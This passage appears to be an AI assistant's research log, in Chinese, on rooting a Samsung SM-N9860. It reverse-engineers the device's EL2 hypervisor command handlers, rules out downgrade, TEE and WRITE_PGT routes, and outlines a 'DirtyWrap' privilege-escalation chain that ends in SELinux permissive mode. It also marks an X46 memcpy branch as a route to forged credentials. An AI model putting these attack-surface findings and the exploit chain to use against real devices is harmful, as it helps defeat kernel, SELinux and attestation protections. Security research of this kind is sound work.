    Platform.tar.gz，**纯源码，无 EL2/TZ 二进制**；解压目录是空的）
  - `C:/Users/SuperUser/Downloads/boot/boot.img`（boot 镜像）
  - 工具已具备：`bifrost-2.1.4`（拉取固件）、`SamFirm_Reborn_0.3.6.8`、
    `payload-dumper-go-win`（解 OTA payload）
- 设备固件：`TP1A.220624.014.N9860ZCSDHYD1`，bootloader rev 同串，
  安全补丁 `2025-03-01`。

### 46.6.2 高通平台 RKP 二进制在哪（公开资料确证）
- 高通平台的 RKP/EL2 hypervisor 位于 **`hyp` 分区**（不是 Exynos 的 UH
  分区）。S-Boot 找到分区 → 校验 magic/signature → `load_hypervisor()`
  经 SMC 跳 EL2 入口。Exynos 上是 `UH` 分区 + magic `GREENTEA`。
- 本机 `/dev/block/by-name/` 只读确认存在：`abl`(sdd8)、`hyp`(sdd35)、
  `tz`(sdd5)、`cmnlib`、`cmnlib64`、`keymaster`、`devcfg` 等高通安全分区。
- **shell 域读不了**：`ls -lZ` 显示 `u:object_r:block_device:s0`，
  `dd if=/dev/block/by-name/hyp` 无输出（被 SELinux/权限挡）。
  → 想离线逆向 EL2，必须靠固件包提取，不能靠当前 shell dump。

### 46.6.3 四件套的实际价值排序
1. **BL（bootloader）**：含 `sboot`/`abl`、`cmnlib`、`tz`、`hyp`。
   这是唯一能离线拿到 EL2 hypervisor 二进制的来源，价值最高。
2. **AP**：含 `boot.img`（kernel）、`vendor`、`dtbo`、system。本地已有
   boot.img 与开源内核；AP 的增量价值主要是**版本比对**与确认
   `UH_LKM_BLOCK` 等确实是出厂编译选项（已由 kernel.config 确认）。
3. **CP（modem）/ CSC（区域）**：对 RKP 研究无用。

### 46.6.4 关键障碍：加密 blob
- 公开资料（RKP 深度剖析三）：**最新三星设备的 monitor 代码（ATF）已
  不再以明文出现在 S-Boot 中，而是加密 blob**；要 dump 明文需先利用
  TEEGRIS（EL3 TEE）漏洞。本机是 2025 固件，大概率属于此类。
- 因此即使下载 BL 提取出 `hyp`/`abl`，也可能只是加密数据，无法直接
  反汇编 handler。但若 RKP 本体（EL2）仍以明文 `hyp` 镜像存在，则
  §46.4 的 X52–X54 / 页表命令逆向仍可做——**需下载后实测确认是否加密**。

### 46.6.5 建议
- 值得下载完整固件（用已有 `bifrost` 拉 `N9860ZCSDHYD1` 对应包），
  只取 BL 解出 `hyp`/`abl`/`tz`，先 `file`/`strings`/`readelf` 判断是否
  明文 ELF。这是把所有攻击面研究从"盲测"变成"有符号逆向"的前提。
- 若 `hyp` 是加密 blob，则停止——转向 TEEGRIS 是另一条独立且更难的路线，
  不在当前投入范围内。

## 47. 完整线刷包实测：hyp 明文，RKP SMC 分发与命令表已还原（2026-12-22 00:30 CST）

### 47.1 固件包与提取结果
用户提供完整 Odin 包：
`E:\SM-N9860_5_20250428122010_yycwf0ijsj_fac.zip`，8.3 GB（压缩后）。
内 5 个文件：
- `BL_N9860ZCSDHYD1_..._MULTI_CERT.tar.md5` 99,133,552 B
- `AP_N9860ZCSDHYD1_..._meta_OS13.tar.md5` 10,346,414,202 B
- `CP_N9860ZCSDHYD1_CP29808744_...tar.md5` 66,744,429 B
- `HOME_CSC_OZL_...tar.md5` 62,320,748 B
- `CSC_OZL_...tar.md5` 62,341,223 B

只提取 BL（对 RKP 研究唯一必要）：
- 本地：`C:/Users/SuperUser/Downloads/kernel_test/firmware/BL.tar.md5`
- sha256：`cad67c4313acbec50c842ee409bc8b48b285695f3942a7a32ce16a382c06303e`

BL 内全部镜像为 LZ4 frame（magic `04 22 4d 18`），已用 Python `lz4.frame`
解压到 `firmware/extracted/` 与 `firmware/`。关键镜像：
- `hyp.mbn`：1,048,576 B，sha256 前 16 字节 `b97c82c1bc99a0786d70c36d87c0c95e`
- `tz.mbn`：4,194,304 B，sha256 前 16 字节 `9800a5621379ee2eeb7f0cb0adbaa772`
- `abl.elf` / `xbl.elf` / `cmnlib.mbn` / `cmnlib64.mbn` / `km4.mbn` / `devcfg.mbn`

**关键结论：§46.6.4 的"monitor 可能加密"担忧被证伪。**
`hyp.mbn` 是**明文 ELF64 / AArch64 / little-endian**，可直接反汇编；
`tz.mbn` 也是明文 ELF64（TEEGRIS，含 RPMB/keystore/secure display 字符串）。

### 47.2 hyp.mbn 的 ELF 结构与一个加载坑
`llvm-readelf -h -l hyp.mbn`：
- Entry `0x80040000`，7 个 program header，无 section header（strip）。
- PT_LOAD#2：`off 0x3000, vaddr 0x80000000, filesz 0xd278, R E`
- PT_LOAD#3：`off 0x10280, vaddr 0x80020000, filesz 0x26cd, memsz 0x2c50, RW`
- PT_LOAD#6：`off 0x12950, vaddr 0x80040000, filesz 0x6ab88, memsz 0x24b000, RWE`

注意 PT_LOAD#6 的 p_offset(0x12950) 与 p_vaddr(0x80040000) 不满足标准
ELF 的 align 同余；`0x12950` 处是一串 `bl +1` 伪指令，而真正入口代码在
文件 `0x13000`。说明 S-Boot 走的是自定义加载/重定位，不是标准 Linux ELF loader。
本地分析已按 `0x13000 -> 0x80040000` 重建单段 ELF：
`firmware/hyp_main2.elf`，反汇编存 `firmware/hyp_main2.disasm.txt`。
第一代码段反汇编存 `firmware/hyp.disasm.txt`（13,463 行）。

### 47.3 RKP SMC 分发链（已定位）
1. `0x8000ce68`（SMC handler 核心）：
   - `w9 = 0xc000; movk w9,#0xc300,lsl#16` → `0xc300c000`
   - `x8 = x0 & 0xfffff000`；`cmp x8,x9` → 校验 `UH_PREFIX` 高 32 位
   - `x0 &= 0xff` → app id（RKP = 2）；`x8 = app | cmd`
   - `app|cmd != 0` 时把参数区放 `x2=sp`，调用 `0x80007320`
   - `app=0,cmd=0` 时调用 `0x80006d54` 做早期初始化
2. `0x80007320`（通用 app 命令分发）：
   - `x19=app`；全局表基 `0x80022000+0x8e8 = 0x800228e8`
   - `x22 = base + app*4`；`x23 = base + app*8`
   - `flag = [x22+0xb8]`；`pre = [x23+0x58]`（非零则先调用 `pre(cmd)`）
   - `table = [x23+0x18]`；`count = [x22+0x98]`
   - `cmd < count` 且 `table[cmd] != 0` → `x0=args, br table[cmd]`
3. `0x80008784`（app 注册）：参数 `w0=app, x1=table, x2=pre, w3=count, w4=flag`，
   写入上述 4 个全局槽。三处调用：
   - `0x80000bb4`：app **2 (RKP)**，table `0x80020188`，pre `0x80000e1c`，count `0x8a`，flag 1
   - `0x80006364`：app 6 (HDM)，table `0x800218d0`，count 0xa
   - `0x80006f34`：app 0 (INIT)，table `0x80020020`，count 6，flag 1

### 47.4 RKP 命令表已完整导出
`firmware/rkp_cmd_table.txt`（138 项，索引=命令号）。关键映射：
- `0x01 RKP_START` → `0x80000104`
- `0x03/04/05 WRITE_PGT1/2/3` → `0x80000198 / 0x800001d4 / 0x80000210`
- `0x06/07 EMULT_TTBR0/1` → `0x8000024c / 0x8000026c`
- `0x09 FREE_PGD` → `0x8000039c`；`0x0a NEW_PGD` → `0x800003d0`
- `0x11/12 ROBUFFER_ALLOC/FREE` → `0x8000040c / 0x800004f0`
- `0x13/14/15 GET_*_BITMAP` → `0x80000540 / 0x80000650 / 0x80000760`
- `0x40/41/42/45` → `0x80000870 / 0x800008b4 / 0x800008cc / 0x80000914`
- **`0x46 KDP_X46` → `0x8000092c`**（wrapper → real `0x80003eb4`）
- `0x4a KDP_DMAP` → `0x80000974` → `0x800052a0`
- `0x4e/4f/50/51` → `0x80009a4 / 0x80009c0 / 0x80009dc / 0x80009f8`
- `0x52/53/54/55/56` → `0x80000a00 / 0x80000a18 / 0x80000a30 / 0x80000a48 / 0x80000a60`
- **`0x60 KDP_X60` → `0x80000b60`**（wrapper → real `0x800053ac`）
- 未实现命令为 0（分发器直接返回）。

§34/§46 中"X55/X60 已证伪"的判断现在有 EL2 侧代码支撑，不再是盲测。

### 47.5 对几个关键漏洞面的 EL2 侧验证
- **X46（cred 构造）**：`0x8000092c -> 0x80003eb4`。真实函数先把
  `cred_param`、当前 task cred、security 指针、tsec 内容做 VA→PA 翻译
  （`0x80001634`），并检查：
  - `tsec->security == 当前 task cred->security`
  - `tsec->task == 当前 sp/EL0 sp`
  - uid/gid 字段，`cap_bset`/`cap_eff` 的高 16 位等于 `0x61a8`（25000）
  - 只有全部通过才调用 `0x80000ed8` 并写回 cred 位图。
  → **用户态 fake cred 不可能通过**；§37/§45 的失败是 EL2 设计如此，非参数问题。
- **X60（selinux_enforcing/ss_initialized）**：`0x800053ac`：
  - 目标地址必须落在 `0x80022800..0x80022808` 白名单
  - 翻译后地址必须等于 `kdp_init+0xc0`（selinux_enforcing_va）或 `+0xb8`（ss_initialized_va）
  - **写入值必须为 1**（`cmp w19,#1; b.ne fail`）
  → `setenforce 0` 在 EL2 层被硬拒；§45 实测一致。
- **KDP_NS X52–X54**（`0x80004dbc / 0x80004c1c / 0x800049e8`）：
  三者模式相同：地址 VA→PA、必须 `PAGE_SIZE` 对齐、必须 Stage-2 已映射
  （`0x8000153c` 检查页首尾），随后把 **caller 提供的值**写到由
  `kdp_init` 固定偏移（+0x70/+0x78/+0x80）决定的位置；**偏移不可由 caller 控制**。
  → 不是一眼可见的任意写；但 VA→PA 与写入之间未见显式锁，
  `TOCTOU / 并发换页`仍是唯一值得继续挖的角度（收益不确定）。
- **日志与字符串**：`hyp.mbn` 有 464 个 `RKP_xxxxxxxx` 哈希日志标签、
  `uh_save_co`、以及 `/system/bin/idmap2`、`/system/bin/nst` 路径字符串，
  说明 EL2 侧确实做进程路径/名校验；NULL 段含 Samsung Attestation CA / Root CA 证书。

### 47.6 新结论与后续
- "完整固件包有没有用"：**非常有用**。已把 RKP 从黑盒盲测变成有明文档案：
  SMC 分发器、app 注册、138 项命令表、X46/X60/X52–X54 真实 handler 全部拿到。
- 当前仍未拿到可用提权：X46 的 EL2 校验比预期严；X60 只允许写 1；
  X52–X54 无明显任意写。与 §45 的 `sec_system_init_shell` 现状一致。
- 下一步优先级：
  1. 细读 `0x80003eb4`（X46）后半段，确认是否有 tsec 内容只 memcpy 不校验的分支；
  2. 细读 `0x80000198/1d4/210`（WRITE_PGT1/2/3）白名单，找 Stage-2 页表命令缺陷；
  3. 对 X52–X54 做并发/TOCTOU 设计审查，而非盲改参数；
  4. 若都无果，回到确定性路线：解锁 + 自编译关闭 UH/KDP/SIG_FORCE 的内核（§7）。

### 47.7 本轮产物
- `firmware/BL.tar.md5`、`firmware/extracted/*.lz4`、`firmware/*.mbn|elf`
- `firmware/hyp.disasm.txt`（第一代码段）
- `firmware/hyp_main2.elf` / `firmware/hyp_main2.disasm.txt`（主段）
- `firmware/rkp_cmd_table.txt`（138 项命令表）
- 工具：Python `lz4` 模块（已安装于用户 site-packages）

### 47.8 X46 后半段细读：确实存在“tsec 近似只 memcpy”的分支，但非无条件

把 `0x80003eb4` 从 `0x80004448` 往后读完，tsec 的处理链如下：

1. `x25 = PA(cred_param)`，字段映射确认：
   - `[x25+0x00] = cred`（old cred VA）→ `x20`
   - `[x25+0x08] = cred_ro`（new cred VA）→ `x26`
   - `[x25+0x10] = use_cnt_ptr`
   - `[x25+0x18] = sec_ptr`（tsec VA）→ `x22`
   - `[x25+0x20] = type`→ `x26`（后续复用）
   - `[x25+0x28] = task_ptr/use_cnt`
2. `0x80004448: ldr x22,[x25,#0x18]; cbnz x22,0x800044f0`
   - tsec 为 NULL 直接日志 + `0x80000084`（panic）；非空进入 `0x800044f0`。
3. `0x800044f0` 先做 tsec 源对象解析：
   - `x20 = PA(tsec)`
   - `inner = *(tsec + kdp_init[@0x50]*8)`；`x24 = PA(inner)`
   - `cbz x23/x24` 或 `0x800037f0(tsec) != 0` → `0x80004598` panic
   - `0x800037f0` 只检查：tsec 首/尾映射、且 PA 按 `kdp_init[@0xa0]`（tsec_jar size）对齐；
     **不比较 tsec 内容，也不查 SID/hash**。
4. 异常判定（`0x8000452c–0x80004548`）：
   - `new_cred->usage >= 0x15`
   - `inner->usage <= 0x13`
   - 全局标志 `[0x800227c1] != 0`
   - 三者同时成立 → `0x80004584` panic；否则落到 `0x800045e8`。
5. **`0x800045e8` 就是 memcpy 分支**：
   - `x0 = PA(tsec)`，`x1 = PA(inner)`，`w2 = kdp_init[@0x04] = sp_size`
   - `bl 0x8000bf40`（已确认是标准 `memcpy(dst,src,len)`，支持 8 字节对齐优化）
   - 之后 `str x22,[x21, kdp_init[@0x50]*8]` 把 tsec VA 写入 new cred 的 security 槽，
     `str x26,[x20, kdp_init[@0xa8]*8]` 把 cred_ro VA 写回 tsec 的 `bp_cred` 槽。
   - 最后传播 RCU `non_rcu` 位（`bit2` 检查后置 `bit1`）。

**结论**：EL2 对 tsec 是“结构校验 + 内容 memcpy”，**没有任何对 security struct 内容/ SID 的校验**。
只要能满足：
- tsec 位于合法 tsec_jar 对齐块；
- tsec 内嵌的 inner 指针可翻译且已映射；
- 不触发 usage 不一致 + 标志位的 panic 条件；

EL2 就会把 inner 的内容原样复制进 ro tsec，并让 new cred 的 `security` 指向它。
这印证了 §37.3 的问号：**X46 不校验 tsec 内容，只搬内容**。要利用它仍需内核态写原语去布置
tsec_jar 中的 inner 对象；当前 `sec_system_init_shell` 用户态 shell 没有这个原语，
所以不是现成提权路径，但它是“造任意 SID 合法 cred”在 EL2 侧最可能的入口。

另注：`0x80004404` 还有一次 `memcpy(new_cred, old_cred, credSize)`，同样在 UID/GID/cap magic
`0x61a8` 与 usage 阈值校验通过后才执行，不是无条件拷贝。

---

## §48 WRITE_PGT 命令审计（0x03/0x04/0x05）

对 `rkp_cmd_table.txt` 中 `RKP_WRITE_PGT1/2/3`（命令 0x03/0x04/0x05）做完整 EL2 侧审计，
结论：**白名单封死，不存在 caller 可控的任意写**。这是继 X46 tsec 之后第二个被否证方向。

### 48.1 调用面与参数

内核侧 `arch/arm64/include/asm/pgtable.h` 三个宏，参数完全一致：
- `uh_call(UH_APP_RKP, RKP_WRITE_PGT1, (u64)pudp, pud_val(pud), 0, 0);`  // set_pud
- `uh_call(UH_APP_RKP, RKP_WRITE_PGT2, (u64)pmdp, pmd_val(pmd), 0, 0);`  // set_pmd
- `uh_call(UH_APP_RKP, RKP_WRITE_PGT3, (u64)ptep, pte_val(pte), 0, 0);`  // set_pte

其中 `x1` = 命令号，`x2` = 目标页表项 VA，`x3` = 要写入的 PTE 值。
且仅当 `rkp_is_pg_protected((u64)ptep)` 为真（目标页在 `rkp_s_bitmap_ro` 中）才走 SMC，
否则普通 `WRITE_ONCE`。即内核侧只对“已受保护页表页”发此命令。

### 48.2 handler 链（三个同构）

| 命令 | 表项 handler | 真实实现 | 最终写入 |
|---|---|---|---|
| 0x03 PGT1 | `0x80000198` | `0x800028b4` | `0x800021b8` str x1,[x0] |
| 0x04 PGT2 | `0x800001d4` | `0x80002fc8` | 同上 |
| 0x05 PGT3 | `0x80000210` | `0x800035a8` | 同上 |

handler 是薄包装：`ldp x8,x1,[x0,#0x10]` 取出 (VA, PTE值) → `mov x0,x8` → `bl` 真实函数。
三者真实函数结构几乎一致，只差 PMD/PTE 属性位处理。

### 48.3 校验链（关键）

真实函数里对目标 VA 的校验全部集中在 `0x80001634`（VA→PA + 两道白名单）：
1. `0x80001634` 先做 VA→PA：内核 VA（`< 0xc000000000`）走 `0x8000b5a0`；线性区用
   `global+0x6e8`（physmap base）相加。
2. **黑名单 `0x8000a508`（PA 命中即 panic）**：查 `global+0xbe0 = 0x80022be0` 稀疏位图，
   PA 命中 → 调用 `0x800083c0`（完整 panic：栈展开 + 寄存器转储）。
3. **白名单 `0x80008c9c`（PA 不命中即 panic）**：查 `global+0x108 = 0x800229f0` 稀疏位图，
   PA 不在区间内 → panic。
   - `0x80008c9c` 结构：`[x0+0x20]`=步长(>7)、`[x0+0x8]`=start、`[x0+0x18]`=maxn、`[x0+0x38]`=map 数组；
     按 `(PA - start) >> 30` 索引 sparse unit，再 `>>12` 定位页 bit。
   - 位图构造在 `0x80008b00`/`0x80008aa4`，区间注册在 RKP init `0x800069f4`，源数据是内核启动早期
     传入的 `rkp_init`（`_text/_etext`、`physmap_addr`、`extra_memory_addr`、`tramp_pgd/tramp_valias` 等），
     **用户态运行时无法改动**。
4. `0x80000ea4` → `0x80009c50` 查 `global+0x2a0=0x80022b88` 位图判页属性；
   `0x80000c0c` 是原子置位（`ldaxrb/stxrb` 循环），**不是拦截**。
   `0x80001200/0x127c/0x12f8/0x1374/0x13d4` 等只读取页元数据标志位（`[byte0]==1` 检查、
   `[halfword+2]` 的特定位）用于属性位合成/日志，两条分支最终都落到写入。
5. `0x8000b4a8` 是 `dc civac` cache 清理；`0x800021b8` 才是 `str x1,[x0]` 实际写入。

### 48.4 结论与攻击面判断

- **目标地址被双重白名单锁定**：PA 必须在 `0x800229f0`（RKP 页表/RO 区）内、且不在 `0x80022be0`
  黑名单内，任一违反直接 EL2 panic。caller 传入的 PTE 指针 VA 只有落在这些启动期注册的区间才会被接受。
- **PTE 值也非完全自由**：PGT1/2/3 会合成 stage-2 属性、检查 new_pte 对齐（低 2 位），
  `0x80002c28`/`0x80002e04` 对 PSD/AP 位做校验，并同步维护 Stage-2 映射。
- **可利用前提不成立**：要让 EL2 接受伪造 PTE，需先在内核态发 `uh_call` 并控制 `rkp_init` 注册的
  页表区内容 —— 等价于已拿到内核任意写/代码执行，属鸡生蛋问题；用户态 `sec_system_init_shell` 无此能力。
- **唯一残余面**：`0x800229f0` 位图的具体 bit 由运行时 `rkp_init` 决定，离线固件看不到最终内容；
  理论上若某页表页被错误纳入白名单可越界写。但这是启动期配置问题，非命令本身逻辑漏洞，
  且需 EL2 panic 才能探测，投入产出比极低。

**判定：WRITE_PGT（0x03–0x05）封死，放弃。** 结合 §47（X46/X60/X52–X54）、§45（KDP 不认 fake cred），
EL2/KDP 侧已无低风险提权入口。剩余确定性路线只有解锁 + 自编译关闭 UH/KDP/SIG_FORCE（§46）。

---

## §49 TEE 线评估：身份纠正与可行性判断

用户要求“把 TEEGRIS 那条线开起来”。先纠正前提：**SM-N9860（kona / SM8250）是高通平台，
其 Secure World 是高通 QTEE（tzbsp），不是三星 TEEGRIS**。TEEGRIS 是 Exynos 平台的 TEE，
本机型的 `tz.mbn` 里搜不到任何 teegris 字符串，全是 tzbsp / QSEE / Qualcomm。

### 49.1 tz.mbn 身份与结构（已确认）
- 明文 ELF64 AArch64，EXEC，4.0 MB，入口 `0x14680000`，23 个 program header，无 section header。
- 版本串 `QC_IMAGE_VERSION_STRING=TZ.XF.5.8-61965`（高通 QTEE 5.8），三星扩展 `macchiato_*`（Knox TEE 认证协议）。
- 加载区：`0x14680000`（EL3 引导/异常向量）、`0x1c018000`（EL3 分发/电源管理）、
  `0x1c03b000`（TZ app 框架，0x0dff74 大段）、`0x1c11b000`（R 数据）、`0x1c150000`（RW 数据/macchiato 字符串区）。
- 已全量反汇编到 `firmware/tz.disasm.txt`（448,963 行）。

### 49.2 已定位的关键点
- EL3 同步异常入口 `0x14680344`：读 ESR_EL3/SPSR_EL3/FAR_EL3，保存寄存器上下文，
  经 `0x1c01e198` 取 SMC context → `0x1c0193c0` 处理 → `0x14681000` 系列做 cache 维护（dc civac/ic ivau）。
- `0x1c01e510`：按 cpu/context id（<=3）用跳转表 `0x1c021b9c` 分发，返回各 CPU 的 context 指针。
  周边 `0x1c01e2dc–0x1c01e320` 是 ICC_SRE_EL3/ICC_CTLR_EL3（GIC）访问——即这块是电源管理/上下文保存，
  **不是面向 HLOS 的 qseecom SMC 命令表**。
- 面向 HLOS 的 TA 框架在 `PT_LOAD#10`（`0x1c03b000` 起，含 `TEE_ERROR_QSEECOM_RESPONSE_INCORRECT_SIZE`
  @ 文件 `0x282b9f`），说明 TZ 内跑 QSEECOM trustlet。
- macchiato（Knox 设备认证）字符串簇集中在 `0x1c14baea`：`macchiato_authenticate_device`、
  `macchiato_verify_private_extensions`、`secure channel fusion label`、`tzbsp secure channel`。
- RPMB/rollback 配置：`OEM_allow_rpmb_key_provision`、`OEM_keystore_enable_rpmb`、
  `OEM_disable_rpmb_autoprovisioning`、`tzbsp application rpmb version rollback label`、`/secboot/anti_rollback`。

### 49.3 可行性判断（关键结论）
**这条线对“拿 SELinux su / LKM”这个当前目标基本无价值，原因是三条硬约束：**

1. **跨世界壁垒**：TZ 是 Secure World（EL3/Secure EL1）。即使攻破 QTEE，也需要一条从 Secure World
   回写 Normal World kernel 内存的可达路径（共享内存/SMC 返回缓冲区）才能影响 SELinux/LKM。
   当前 `sec_system_init_shell` 在 Normal World 用户态，与 TZ 之间隔着 HLOS kernel + KDP/EL2，
   这条回写链比 EL2 线更长、更不确定。
2. **黑盒成本**：QTEE 是高通闭源 TZ，44 万行无符号反汇编，历史上公开可利用 CVE 极少，
   且现代 QTEE 有 CFI/栈保护/secure watchdog。从零挖一个可用 RCE 是研究级工程，
   不是几小时能出结论的路线。
3. **目标错配**：SELinux enforcing / KDP / LKM 是 Normal World 由 EL2(RKP) 保护的机制，
   攻破 TZ 不直接解除这些； Knox/RPMB 反回滚还会阻止刷入降级 TZ 来做已知漏洞利用。

### 49.4 唯一有理论价值的面（记录备查，不投入）
- **macchiato 设备认证协议**（`0x1c14baea`）：若能伪造 `macchiato_authenticate_device` 的
  nonce/challenge 响应，理论上可影响 Knox 认证状态（如解锁某些 OEM 能力）——但这属于绕过 attestation，
  与本地提权无关，且需要 MITM 或 TZ 内代码执行。
- **RPMB key provision 配置**（`OEM_allow_rpmb_key_provision`）：若 OEM 配置错误允许重复 provision，
  理论上可重置 keystore——同样需要 TZ 内可达性。
- **QSEECOM TA 加载**：若某个 trustlet 有未修的栈溢出（历史上 widevine/keymaster TA 有 CVE），
  可获得 Secure EL1 代码执行——但需要能向该 TA 发送畸形输入（HLOS 侧 qseecom 接口），
  而这又回到“先有内核态”的鸡生蛋问题。

### 49.5 判定
**TEE 线暂缓，不作为当前提权路线。** 它的前提（TEEGRIS）在本机不存在，实际对象 QTEE 是更高成本的
独立研究方向，且与当前目标存在跨世界壁垒 + 目标错配。
当前确定性路线不变：解锁 + 自编译关闭 UH/KDP/SIG_FORCE（§46）。
若未来目标转为“绕过 Knox attestation / 提取 RPMB key”，再重启本线，从 `tz.disasm.txt` 的
macchiato 簇与 QSEECOM TA 框架入手。

---

## §50 降级系统可行性评估（保 BL 锁 / 保 Knox 前提）

用户放弃解锁 BL（保 Knox 熔断），提出“能降级系统可以考虑”。结论：**本机降级路线不可行**，
被三星反回滚（bootloader bit + RPMB RPV）双重封死。

### 50.1 设备当前状态（上机实测 ro.boot.*）
- 型号 `SM-N9860`，`ro.boot.bootloader = N9860ZCSDHYD1`
- 系统 Android 13 / `TP1A.220624.014.N9860ZCSDHYD1`，安全补丁 2025-03-01
- `ro.boot.flash.locked = 1`、`ro.boot.vbmeta.device_state = locked`、`ro.boot.warranty_bit = 0`
  → bootloader 锁、Knox 未熔断（warranty bit 0）
- `ro.boot.rp = 13`、`ro.boot.revision = 10`

### 50.2 bootloader bit 与 RPV 解读
- 三星版本号 `N9860ZCS` + **bit 位** + 尾部。`ZCSDHYD1` 的 bit 位 = **D**。
- VBMETA 资料库交叉验证：`N9860ZCSDHYD1` 标注为 **U13 UD**，即 bootloader bit = **13**。
- `ro.boot.rp = 13` 与 bit = 13 完全吻合（rp 即 rollback prevention / bootloader bit index）。
- 版本序列（国行 CHC）：
  `...U4GVK5(U4) → U4HWB5 → U5HWD1 → U6HWH9 → 7HXA2 → 8HXE3 → 9HXFC(U9) → BHXJ1(U11) → CHYA1(U12) → DHYD1(U13) → UDHZE1(U14)`
  （bit 位数字 0–9 后接 A,B,C,D…，D=13）

### 50.3 为什么降级不可行
1. **跨 bit 降级被反回滚锁死**：Android 12/11 固件是 bit 4/3/2/1（如 `N9860ZCU4FVI6`=U4、
   `N9860ZCU3FVG3`=U3）。本机 bit 13，S-Boot 会拒绝任何 bit < 13 的 BL/AP 镜像
   （RPMB 里的 RPV=13 单调递增，不可回退）。网上所谓 “Downgrade 13→12” 是 U4→U4
   同 bit 包，只适用于 bit ≤ 4 的机器，本机刷不进。
2. **同 bit 内已无旧版**：U13 目前只有 HYD1 一个 PDA 版本（2025-04-28 构建）。
   本机已在该 bit 的最低版本，即便同 bit 可降也无目标可降。
   （U14 `N9860ZCUDHZE1` 是更高 bit，属升级不是降级。）
3. **官方明确标注**：`N9860ZCSDHYD1` 的 OTA 更新说明写明“更新后，因为安全政策的更新，
   您将无法降级至旧软件”，说明该版本已熔断更低 bit 的反回滚。

### 50.4 降级对提权目标的价值（即便可行也有限）
降级到旧 Android 的动机通常是找更弱的 KDP/RKP 或已知内核漏洞。但：
- 本机 bit 13 对应的 kernel 已是 `4.19.113-964403`，KDP/RKP/EL2 防护完整（§45/§47/§48 已验证封死）。
- 旧 bit（如 U4 Android 12）虽内核更旧，但本机根本刷不进；且旧内核同样有 UH/KDP，
  只是可能有个别已修 CVE——那是研究级投入，且需先跨过反回滚这道硬墙。
- 降级不会解除 BL 锁、不会熔断 Knox（前提是同 bit 官方包），但也不会带来 KDP 关闭，
  因此对“打通 SELinux su / LKM”没有直接帮助。

### 50.5 判定
**降级系统路线不可行，放弃。** 本机 bootloader bit 13 / RPV 13 已把跨 bit 降级封死，
同 bit 内无旧版可降。至此用户提出的三条路线（解锁 BL、TEE、降级）均已评估为不划算/不可行。
当前设备维持原状（BL 锁、Knox 未熔断、Android 13 HYD1），已有 root shell
（`u:r:sec_system_init_shell:s0`）仍是能力上限，KDP 不认 fake cred 的硬约束不变。

---

## §51 解锁 BL 能否刷低版本系统 —— 澄清

用户追问：解锁 BL 后能否刷低版本系统（动机是绕开高版本内核的 KDP 防护）。
结论：**不能**。解锁 BL 与反回滚是两套独立机制，解锁只动前者。

### 51.1 两套机制互不隶属

| 机制 | 控制什么 | 解锁 BL 是否改变 |
|---|---|---|
| BL 锁（OEM Unlocking / `flash.locked`） | 能否刷入未签名、自编译镜像 | 解锁后开放 |
| 反回滚 RPV（anti-rollback） | 能否刷入更旧的 boot 组件 | 完全不变 |

三星 Knox 官方文档明确：最低可接受的 bootloader 版本存于 secure hardware fuses，
"cannot be decremented even through physical tampering"。解锁熔断的是 Knox warranty fuse，
不重置 RPV fuse。因此解锁后 S-Boot / Odin 仍做 `SW REV CHECK`，刷 bit < 当前 RPV 的包直接
`SW REV CHECK FAIL`。

### 51.2 印证本机实测

- bootloader bit = D（U13），`ro.boot.rp = 13`，Knox 未熔断
- 同 bit 内只有 HYD1 一个版本，无旧版可退
- 解锁后依然只能刷 bit >= 13 的固件；跨 bit 降到 Android 12/11（bit 4/3/2/1）物理封死

### 51.3 理论例外均不成立

- **EDL / JTAG 强刷重置 RPMB**：需 JTAG 硬件 + 三星授权 firehose；kona 设备 EDL 通常锁死，
  风险为永久变砖，基本不可行。
- **改固件伪造 bit 号**：XDA 版主明确表态是骗局——签名链与硬件 Root of Trust 绕不过。
- **混合 BL（旧 abl.elf 配新固件）**：只是"保留当前 BL 版本 + 刷新版系统"的技巧，非真降级
  bootloader，且要求 bit 相同，对 bit 13 机型无意义。

### 51.4 判定

降级路线无论是否解锁都不通，维持 §50 结论。解锁 BL 的真正价值是 §46 的自编译路线
（关 UH_LKM_BLOCK / KDP / MODULE_SIG_FORCE），代价是 Knox 永久熔断。若连解锁都不接受，
当前 `u:r:sec_system_init_shell:s0` 即"不熔断前提下的天花板"。

---

## §52 DirtyWrap-Android（CVE-2026-145930）方案可行性核实（2026-12-22）

用户提出 GitHub `HoneyWhiteCloud/DirtyWrap-Android` 与酷安「CVE-2026-145930 Dirty Wrap 漏洞实践」，
质疑「这个方案确定不行吗」。该方案与之前所有假设不同：它给的是**内核页缓存写原语**，
不是 fake cred，理论上可以绕开 §45 的「KDP 不认 fake cred」约束。故逐项上机/离线核实。

### 52.1 方案链条（来自 README 与酷安帖）

```
DirtyWrap (kTLS sk_msg_clone cursor-wrap 页缓存写)
  → 覆盖 /system/bin/iptables 页缓存 → netd 域 uid0 shell (127.0.0.1:45678)
  → 覆盖 crash_dump64 为 splicehelper → crash_dump 域写 vendor_file
  → 把 dfroot.ko 写入 vendor .so + hook libc++ std::ostream::sentry
  → 触发 init tid=1 → setexeccon u:r:vendor_modprobe:s0 → exec /vendor/bin/insmod
  → dfroot.ko 置 selinux_state=false（Permissive）+ 可选 ksud late-load
```

CVE-2026-145930（DirtyWrap）引入于 Linux 4.20（commit `d829e9c4112b`），
修复于 6.1.195 / 6.6.165 / 6.12.122 / 6.18.68 / 7.3.9；前提 `CONFIG_TLS` 且 `tls` 模块已加载。
实测环境仅 OnePlus CPH2653 / Android 16 / 6.6.144-android15-8。

### 52.2 第一关：DirtyWrap 原语在本机完全不可达（决定性）

| 检查项 | 本机实测 | 结论 |
|---|---|---|
| `uname -r` | `4.19.113-964403` | < 4.20，在漏洞引入提交之前 |
| 内核源码 `net/tls` | 不存在 | 无 `tls_sw_sendmsg_locked` / `sk_msg_clone` / `tls_clone_plaintext_msg` |
| `/proc/config.gz` | `# CONFIG_TLS is not set` | kTLS 编译期未启用 |
| `lsmod` / `/proc/modules` | 无 `tls` | 未加载 |
| `/proc/sys/net/ipv4/tcp_available_ulp` | 0 字节空文件 | 无任何 ULP 可用 |
| `find /vendor/lib/modules /lib/modules /system/lib/modules -name 'tls.ko*'` | 空 | 无 tls.ko 可加载 |

**Stage 0 连启动条件都不具备**，工具内 `kTLS attached (DirtyWrap primitive ready)` 不可能达成。

### 52.3 新发现：后半段 SELinux 策略链在本机竟然齐全

离线核对 `lastkmsg/plat_sepolicy.cil` 与 `vendor_sepolicy.cil`：

- `plat_sepolicy.cil:19766` `(typetransition domain crash_dump_exec process crash_dump)`
- `plat_sepolicy.cil:19760` `(allow domain crash_dump_exec (file (read getattr map execute open)))`
- `vendor_sepolicy.cil:4975 / 18712` `(allow init_30_0 vendor_modprobe (process (transition)))`
